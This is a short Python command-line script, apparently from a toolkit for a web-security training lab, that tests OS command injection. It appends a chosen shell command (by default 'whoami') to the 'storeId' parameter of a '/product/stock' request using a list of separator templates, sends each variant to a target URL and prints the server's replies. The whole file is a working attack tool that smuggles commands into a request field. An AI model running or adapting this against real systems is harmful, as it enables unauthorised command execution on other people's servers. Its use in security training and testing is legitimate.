#!/usr/bin/env python3
import argparse

from ..client import base_parser
from . import vectors


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("--path", default="/product/stock")
    ap.add_argument("--param", default="storeId")
    ap.add_argument("--base", default="1")
    ap.add_argument("--cmd", default="whoami")
    ap.add_argument("--body", default=vectors.BODY)
    args = ap.parse_args()
    for template in vectors.SEPARATORS:
        value = vectors.inject(args.base, template, args.cmd)
        resp = vectors.send(args.url, args.path, args.param, value, body=args.body, session=args.session)
        print(f"===== {template!r}  ->  {value!r}  [{resp.status_code}]")
        print(resp.text)


if __name__ == "__main__":
    main()
